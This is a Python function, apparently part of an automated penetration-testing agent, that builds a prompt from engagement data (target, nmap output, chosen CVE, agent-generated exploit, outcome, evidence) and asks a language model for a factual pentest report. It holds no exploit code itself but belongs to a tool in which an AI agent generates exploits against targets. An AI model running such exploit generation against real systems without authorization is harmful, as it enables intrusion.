    """The AI writes a professional penetration-test report from the engagement
    data. Factual only — if exploitation failed, it says so."""
    e = engagement or {}
    if not cfg_get(cfg, "live"):
        return ("# Penetration Test Report (simulation)\n\n"
                "Turn Live on so the model writes the full report from real engagement data.")
    import requests
    ctx = (
        f"Target: {e.get('target','?')}    OS/arch: {cfg_get(cfg,'target_os')}\n"
        f"Open services (nmap):\n{(e.get('services_text') or '(none)')[:1200]}\n\n"
        f"Vulnerability the agent selected: {e.get('cve','?')}\n"
        f"Agent's rationale: {e.get('reason','')}\n\n"
        f"Exploit the agent generated:\n{(e.get('generated') or '')[:1400]}\n\n"
        f"Execution outcome: {'SUCCESS - a session/shell was obtained' if e.get('success') else 'FAILED - no session was created'}\n"
        f"Evidence / proof:\n{(e.get('proof') or e.get('exec_output') or '(none)')[:1200]}\n"
    )
    prompt = ("You are a senior penetration tester writing up an AUTHORIZED, isolated-lab assessment. "
              "Using ONLY the engagement data below, write a concise, professional penetration-test report "
              "in Markdown. Use these sections, in order: "
              "## Executive Summary; ## Target & Scope; ## Finding (name the CVE, give a CVSS v3.1 severity "
              "rating with a one-line justification); ## Exploitation Narrative (what the agent did, step by "
              "step); ## Evidence; ## Impact; ## Remediation. "
              "Be strictly factual: if exploitation FAILED, report it as a failed attempt and explain the likely "
              "reason - do not claim access that was not obtained, and do not invent output. Keep it tight.\n\n"
              "=== ENGAGEMENT DATA ===\n" + ctx)
    try:
        r = requests.post(cfg_get(cfg, "api_url"), timeout=180,
                          headers={"Authorization": f"Bearer {cfg_get(cfg, 'api_key')}",
                                   "Content-Type": "application/json"},
                          json={"model": cfg_get(cfg, "model"),
                                "messages": [{"role": "user", "content": prompt}],
                                "max_tokens": 1200, "temperature": 0.3})
        if r.status_code != 200:
            return f"[report generation failed: HTTP {r.status_code}]"
        return r.json()["choices"][0]["message"]["content"].strip()
    except Exception as ex:
        return f"[report generation error: {ex}]"
